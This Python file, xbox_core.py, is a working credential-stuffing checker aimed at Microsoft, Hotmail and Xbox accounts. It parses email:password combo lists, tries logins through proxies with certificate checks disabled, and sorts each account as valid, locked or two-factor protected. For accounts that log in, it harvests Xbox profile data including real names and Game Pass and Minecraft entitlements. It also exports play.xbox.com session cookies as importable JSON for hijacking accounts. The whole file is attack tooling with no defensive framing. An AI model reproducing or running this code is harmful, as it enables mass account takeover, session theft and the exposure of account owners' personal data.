# xbox_core.py
import re, time, urllib.parse, json
import requests, urllib3
from urllib.parse import urlparse, parse_qs
from requests.adapters import HTTPAdapter

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

USER_AGENT = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
              '(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36')

def xbox_extract_ppft(text):
    for pat in [r'name="PPFT"[^>]*value="([^"]+)"',
                r'value="([^"]+)"[^>]*name="PPFT"',
                r'"PPFT":"([^"]+)"',
                r'"sFTTag":"<input[^>]*value=\\"([^\\"]+)\\"']:
        m = re.search(pat, text, re.IGNORECASE)
        if m:
            t = m.group(1)
            return t.replace('\\/', '/').replace('\\"', '"').replace('\\x26', '&')
    return None

def xbox_extract_url_post(text):
    for pat in [r'"urlPost":"([^"]+)"', r"urlPost:'([^']+)'",
                r'id="fmHF"\s+action="([^"]+)"',
                r'action="([^"]+)"[^>]*id="fmHF"']:
        m = re.search(pat, text, re.IGNORECASE)
        if m: return m.group(1).replace('\\/', '/')
    return None

def xbox_fetch_full_profile(session, xb_token, uhs):
    profile = {'gamertag': 'N/A','gamerscore': '0','gscore_int': 0,'xuid': 'N/A',
               'account_tier': '','real_name': '','titles': [],'total_titles': 0,
               'total_gs_from_titles': 0,'total_achievements': 0,
               'total_achievements_available': 0,'has_minecraft_title': False}
    xb_headers = {'Content-Type': 'application/json', 'Accept': 'application/json'}
    try:
        pl = {"Properties": {"SandboxId": "RETAIL", "UserTokens": [xb_token]},
              "RelyingParty": "http://xboxlive.com", "TokenType": "JWT"}
        xr = session.post('https://xsts.auth.xboxlive.com/xsts/authorize',
                          json=pl, headers=xb_headers, timeout=25)
        if xr.status_code != 200: return profile
        xd = xr.json(); xt = xd['Token']
        xui = xd.get('DisplayClaims', {}).get('xui', [{}])[0]
        xuid = xui.get('xid', '')
        if xuid: profile['xuid'] = xuid
        ah = {"Authorization": f"XBL3.0 x={uhs};{xt}",
              "x-xbl-contract-version": "2",
              "Accept": "application/json", "Accept-Language": "en-US"}
        try:
            pr = session.get(
                "https://profile.xboxlive.com/users/me/profile/settings"
                "?settings=Gamertag,Gamerscore,AccountTier,ModernGamertag,"
                "RealName,PublicGamerpic,AppDisplayName",
                headers=ah, timeout=25)
            if pr.status_code == 200:
                pr.encoding = 'utf-8'
                for s in pr.json().get('profileUsers', [{}])[0].get('settings', []):
                    sid = s.get('id'); val = s.get('value', '')
                    if sid == 'Gamertag': profile['gamertag'] = val
                    elif sid == 'Gamerscore':
                        profile['gamerscore'] = val
                        try: profile['gscore_int'] = int(val)
                        except: pass
                    elif sid == 'AccountTier': profile['account_tier'] = val
                    elif sid == 'ModernGamertag' and val and profile['gamertag'] == 'N/A':
                        profile['gamertag'] = val
                    elif sid == 'RealName': profile['real_name'] = val
        except: pass
        if profile['xuid'] != 'N/A':
            try:
                url = (f"https://titlehub.xboxlive.com/users/xuid({profile['xuid']})"
                       f"/titles/titlehistory/decoration/Achievement,Image,Detail")
                r = session.get(url, headers=ah, timeout=25)
                if r.status_code == 200:
                    r.encoding = 'utf-8'
                    titles = r.json().get('titles', [])
                    gs_t = 0; ach_t = 0; ach_av = 0
                    for t in titles:
                        ach = t.get('achievement', {}) or {}
                        if not ach:
                            ach = (t.get('detail', {}) or {}).get('achievement', {}) or {}
                        cg = ach.get('currentGamerscore', 0) or 0
                        tg = ach.get('totalGamerscore', 0) or 0
                        ca = ach.get('currentAchievements', 0) or 0
                        ta = ach.get('totalAchievements', 0) or 0
                        name = (t.get('name') or 'Unknown').strip()
                        gs_t += cg; ach_t += ca; ach_av += ta
                        if ('minecraft' in name.lower()
                                and 'dungeons' not in name.lower()
                                and 'legends' not in name.lower()):
                            profile['has_minecraft_title'] = True
                        profile['titles'].append({
                            'name': name, 'type': t.get('type', ''),
                            'devices': t.get('devices', []),
                            'current_achievements': ca, 'total_achievements': ta,
                            'current_gs': cg, 'total_gs': tg,
                            'progress': ach.get('progressPercentage', 0) or 0})
                    profile['total_titles'] = len(profile['titles'])
                    profile['total_gs_from_titles'] = gs_t
                    profile['total_achievements'] = ach_t
                    profile['total_achievements_available'] = ach_av
            except: pass
    except: pass
    return profile

def check_hotmail_valid(email, password, proxy=None):
    session = requests.Session()
    session.verify = False
    session.headers.update({'User-Agent': USER_AGENT, 'Accept-Language': 'en-US,en;q=0.9'})
    if proxy: session.proxies = {"http": proxy, "https": proxy}
    try:
        session.cookies.set('MSPRequ', 'id=N&lt=1716447264&co=1')
        session.cookies.set('uaid', 'a5b22c26bc704002ac309462e8d061bb')
        session.cookies.set('MSPOK', '$uuid-13a3c70b-5026-45a1-84df-99ba880a29e1')

        login_url = 'https://login.live.com/ppsecure/post.srf'
        content_template = (
            'ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid='
            '&PPFT=-Div0Bt28gmyaHIfgDZtd5xvxnb7eeDAQOIjXkqyoF1ekQB6gLEqbSdzNE05qpz*B1Q82VKHs*RNXPa8xZG1TJS5HGKjFMxGcQ51PMU77ulAR%21JjAUTPM*Am5lkZU6Sa%21wIdI6zYnUI8VYQHQOCJLb*lRsaiV5MhGQieznZ%21EynMuuBHbBfLr28btqCBqLhzZXQ%24%24'
            '&PPSX=Pa&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=1'
            '&isSignupPost=0&isRecoveryAttemptPost=0&i13=1&login={US}&loginfmt={US}&type=11&LoginOptions=1'
            '&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={PS}'
        )
        data = content_template.format(US=urllib.parse.quote(email), PS=urllib.parse.quote(password))
        headers = {'Content-Type': 'application/x-www-form-urlencoded',
                   'Origin': 'https://login.live.com',
                   'Referer': 'https://login.live.com/'}
        response = session.post(login_url, data=data, headers=headers,
                                allow_redirects=True, timeout=18)

        if '/cancel?mkt=' in response.text:
            form_match = re.search(r'action=["\']([^"\']+)["\']', response.text)
            if form_match:
                form_inputs = {}
                for m in re.finditer(r'<input[^>]*type=["\']hidden["\'][^>]*>',
                                     response.text, re.IGNORECASE):
                    tag = m.group(0)
                    name_m = re.search(r'name=["\']([^"\']*)["\']', tag, re.IGNORECASE)
                    value_m = re.search(r'value=["\']([^"\']*)["\']', tag, re.IGNORECASE)
                    if name_m: form_inputs[name_m.group(1)] = value_m.group(1) if value_m else ''
                if 'pprid' in form_inputs and 'ipt' in form_inputs and 'uaid' in form_inputs:
                    form_data = {'pprid': form_inputs['pprid'],
                                 'ipt': form_inputs['ipt'],
                                 'uaid': form_inputs['uaid']}
                    response = session.post(form_match.group(1), data=form_data,
                                            allow_redirects=True, timeout=15)

        text_lower = response.text.lower()
        url_lower = response.url.lower()

        if any(x in response.url for x in ['identity/confirm', 'Email/Confirm',
                                           'account.live.com/identity']): return 'twofa'
        if "help us protect your account" in text_lower or "verify your identity" in text_lower:
            return 'twofa'
        if "account.live.com/recover" in url_lower or "recover?mkt" in url_lower: return 'twofa'
        if any(x in response.url for x in ['/Abuse', 'account.microsoft.com/Abuse']): return 'locked'
        if "help us secure your account" in text_lower or "unusual activity on your microsoft account" in text_lower:
            return 'locked'

        cookies_str = str(session.cookies)
        login_success = (
            ('MSAAUTHP' in cookies_str and ('MSPPre' in cookies_str or 'MSPCID' in cookies_str)) or
            ('MSPOK' in cookies_str and 'WLSSC' in cookies_str) or
            ('MSPOK' in cookies_str and 'OParams' in cookies_str) or
            ('oauth20_desktop.srf' in response.url and 'MSPOK' in cookies_str)
        )
        if login_success: return 'valid'
        if any(x in text_lower for x in ["password is incorrect", "account doesn't exist",
                                         "that microsoft account doesn't exist",
                                         "sign-in name or password is incorrect"]):
            return 'bad'
        return 'bad'
    except:
        return 'error'
    finally:
        try: session.close()
        except: pass

def extract_cookies_json(session):
    cookies_list = []
    for cookie in session.cookies:
        c = {
            "name": cookie.name,
            "value": cookie.value,
            "domain": cookie.domain,
            "hostOnly": not cookie.domain.startswith('.'),
            "path": cookie.path,
            "secure": cookie.secure,
            "httpOnly": False,
            "sameSite": "no_restriction",
            "session": cookie.expires is None,
            "firstPartyDomain": "",
            "partitionKey": None,
            "storeId": None
        }
        if cookie.expires:
            c["expirationDate"] = cookie.expires
        cookies_list.append(c)
    return json.dumps(cookies_list, indent=4)

def xbox_check_account(email, password, proxy=None):
    adapter = HTTPAdapter(pool_connections=50, pool_maxsize=50)
    result = {'status': 'error', 'info': 'unknown'}

    for attempt in range(2):
        session = requests.Session()
        session.verify = False
        session.mount('https://', adapter)
        session.mount('http://', adapter)
        session.headers.update({"User-Agent": USER_AGENT})
        if proxy: session.proxies = {"http": proxy, "https": proxy}
        try:
            sfu = ("https://login.live.com/oauth20_authorize.srf?"
                   "client_id=00000000402B5328&"
                   "redirect_uri=https://login.live.com/oauth20_desktop.srf&"
                   "scope=service::user.auth.xboxlive.com::MBI_SSL&"
                   "display=touch&response_type=token&locale=en")
            resp = session.get(sfu, timeout=20)
            sft = xbox_extract_ppft(resp.text)
            up  = xbox_extract_url_post(resp.text)

            if not sft or not up:
                session.close()
                hm = check_hotmail_valid(email, password, proxy)
                if hm == 'valid':  return {'status': 'hotmail'}
                if hm == 'twofa':  return {'status': 'twofa'}
                if hm == 'locked': return {'status': 'locked'}
                if hm == 'error':  return {'status': 'error', 'info': 'hotmail error'}
                return {'status': 'bad'}

            ld = {'login': email, 'loginfmt': email, 'passwd': password,
                  'PPFT': sft, 'type': '11', 'NewUser': '1',
                  'LoginOptions': '3', 'i19': '0'}
            h = {'Content-Type': 'application/x-www-form-urlencoded',
                 'Referer': sfu, 'Origin': 'https://login.live.com'}
            lr = session.post(up, data=ld, headers=h, allow_redirects=True, timeout=20)

            ms = None
            if 'access_token' in lr.url:
                ms = parse_qs(urlparse(lr.url).fragment).get('access_token', [None])[0]
            elif 'access_token' in lr.text.lower():
                tm = re.search(r'access_token=([^&\s\"\']+)', lr.text.lower())
                if tm: ms = tm.group(1)

            if not ms:
                if any(x in lr.text.lower() for x in
                       ["password is incorrect", "account doesn't exist",
                        "that microsoft account doesn't exist"]):
                    session.close(); return {'status': 'bad'}
                if any(x in lr.text.lower() for x in
                       ["recover", "identity/confirm", "locked",
                        "help us protect", "verify your identity", "abuse"]):
                    session.close(); return {'status': 'twofa'}
                session.close()
                hm = check_hotmail_valid(email, password, proxy)
                if hm == 'valid':  return {'status': 'hotmail'}
                if hm == 'twofa':  return {'status': 'twofa'}
                if hm == 'locked': return {'status': 'locked'}
                return {'status': 'bad'}

            pl = {"Properties": {"AuthMethod": "RPS",
                                 "SiteName": "user.auth.xboxlive.com",
                                 "RpsTicket": ms},
                  "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"}
            xh = {'Content-Type': 'application/json', 'Accept': 'application/json'}
            xr = session.post('https://user.auth.xboxlive.com/user/authenticate',
                              json=pl, headers=xh, timeout=20)

            if xr.status_code != 200:
                session.close()
                hm = check_hotmail_valid(email, password, proxy)
                if hm == 'valid': return {'status': 'hotmail'}
                return {'status': 'error', 'info': 'xbox auth failed'}

            xt  = xr.json()['Token']
            uhs = xr.json()['DisplayClaims']['xui'][0]['uhs']
            full = xbox_fetch_full_profile(session, xt, uhs)

            gt = full['gamertag']; gs = full['gamerscore']; gi = full['gscore_int']
            hgp = hmc = False; gpt = ""; mce = ""

            try:
                xp = {"Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]},
                      "RelyingParty": "rp://api.minecraftservices.com/", "TokenType": "JWT"}
                xmr = session.post('https://xsts.auth.xboxlive.com/xsts/authorize',
                                   json=xp, headers=xh, timeout=20)
                if xmr.status_code == 200:
                    xmt = xmr.json()['Token']
                    ma = session.post('https://api.minecraftservices.com/authentication/login_with_xbox',
                                      json={'identityToken': f"XBL3.0 x={uhs};{xmt}"},
                                      headers={'Content-Type': 'application/json'}, timeout=20)
                    if ma.status_code == 200:
                        mt = ma.json().get('access_token')
                        if mt:
                            er = session.get('https://api.minecraftservices.com/entitlements/mcstore',
                                             headers={'Authorization': f'Bearer {mt}'}, timeout=20)
                            if er.status_code == 200: mce = er.text
            except: pass

            if 'product_game_pass_ultimate'  in mce: gpt = "Game Pass Ultimate"; hgp = True
            elif 'product_game_pass_pc'      in mce: gpt = "PC Game Pass";         hgp = True
            elif 'product_game_pass_console' in mce: gpt = "Xbox Game Pass Console"; hgp = True

            hmc = 'product_minecraft' in mce
            if not hmc and full.get('has_minecraft_title'): hmc = True

            # HIT PLAY.XBOX.COM FOR COOKIES BEFORE CLOSING
            cookies_json = ""
            if hgp:
                try:
                    session.get("https://play.xbox.com/", timeout=15)
                    cookies_json = extract_cookies_json(session)
                except: pass

            session.close()

            data = {'gamertag': gt, 'gamerscore': gs, 'gscore_int': gi,
                    'xuid': full['xuid'], 'account_tier': full['account_tier'],
                    'real_name': full.get('real_name', ''),
                    'titles': full['titles'], 'total_titles': full['total_titles'],
                    'total_gs_from_titles': full['total_gs_from_titles'],
                    'total_achievements': full.get('total_achievements', 0),
                    'total_achievements_available': full.get('total_achievements_available', 0),
                    'gp_type': gpt, 'has_mc': hmc, 'cookies': cookies_json}

            if hgp:                                return {'status': 'gamepass',  'data': data}
            elif hmc:                              return {'status': 'minecraft', 'data': data}
            elif gi > 0 or full['total_titles'] > 0: return {'status': 'gscore',    'data': data}
            return {'status': 'valid', 'data': data}

        except requests.exceptions.RequestException: time.sleep(0.8)
        except Exception as e:
            result = {'status': 'error', 'info': str(e)[:50]}; time.sleep(0.5)
        finally:
            try: session.close()
            except: pass
    return result

def parse_combos_from_text(text):
    out = []
    for line in text.splitlines():
        line = line.strip()
        if ':' in line:
            parts = line.split(':', 1)
            if len(parts) == 2 and parts[0].strip() and parts[1].strip():
                out.append((parts[0].strip(), parts[1].strip()))
    return out

def filter_valid_combos(combos):
    from config import ALLOWED_DOMAINS
    filtered = []
    for email, password in combos:
        em = email.lower().strip()
        if '@' not in em: continue
        dom = em.rsplit('@', 1)[1]
        if dom in ALLOWED_DOMAINS:
            filtered.append((email, password))
    return filtered
